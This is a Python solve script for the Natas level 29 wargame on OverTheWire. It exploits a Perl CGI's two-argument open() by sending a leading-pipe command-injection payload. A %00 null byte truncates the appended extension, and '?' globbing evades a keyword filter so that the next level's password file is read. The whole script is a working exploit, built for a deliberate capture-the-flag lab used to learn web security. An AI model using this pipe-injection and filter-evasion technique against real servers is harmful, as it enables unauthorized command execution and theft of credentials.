#!/usr/bin/env python3
# natas29: index.pl runs open(FD, "$f.txt") (2-arg Perl open). A leading '|' makes
# Perl execute the string as a command; a %00 null byte truncates the appended
# ".txt". Input matching /natas/ is blocked, so the path is globbed with '?'
# (n?tas) to avoid the literal word. With a leading-pipe write handle, the
# command's stdout is printed by the CGI AFTER the </html> tag, so we read the
# password (32 alnum chars) from the page tail.
import sys, re, urllib.request, base64
PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas29_password>")
AUTH = base64.b64encode(f'natas29:{PW}'.encode()).decode()
BASE = 'http://natas29.natas.labs.overthewire.org/index.pl?file='

def run(enc_payload):
    req = urllib.request.Request(BASE + enc_payload)
    req.add_header('Authorization', 'Basic ' + AUTH)
    for _ in range(8):
        try:
            html = urllib.request.urlopen(req, timeout=10).read().decode(errors='replace')
            tail = html.split('</html>', 1)[1] if '</html>' in html else html
            return tail
        except Exception:
            pass
    return ''

for cmd in ('cat', 'more', 'head', 'tail'):
    # | <cmd> /etc/n?tas_webpass/n?tas30 \0   ('?' globs past the /natas/ filter)
    payload = '|' + cmd + '%20/etc/n%3Ftas_webpass/n%3Ftas30%20%00'
    out = run(payload)
    m = re.search(r'\b([a-zA-Z0-9]{32})\b', out)
    if m:
        print(m.group(1))
        break
else:
    print('NOT FOUND')
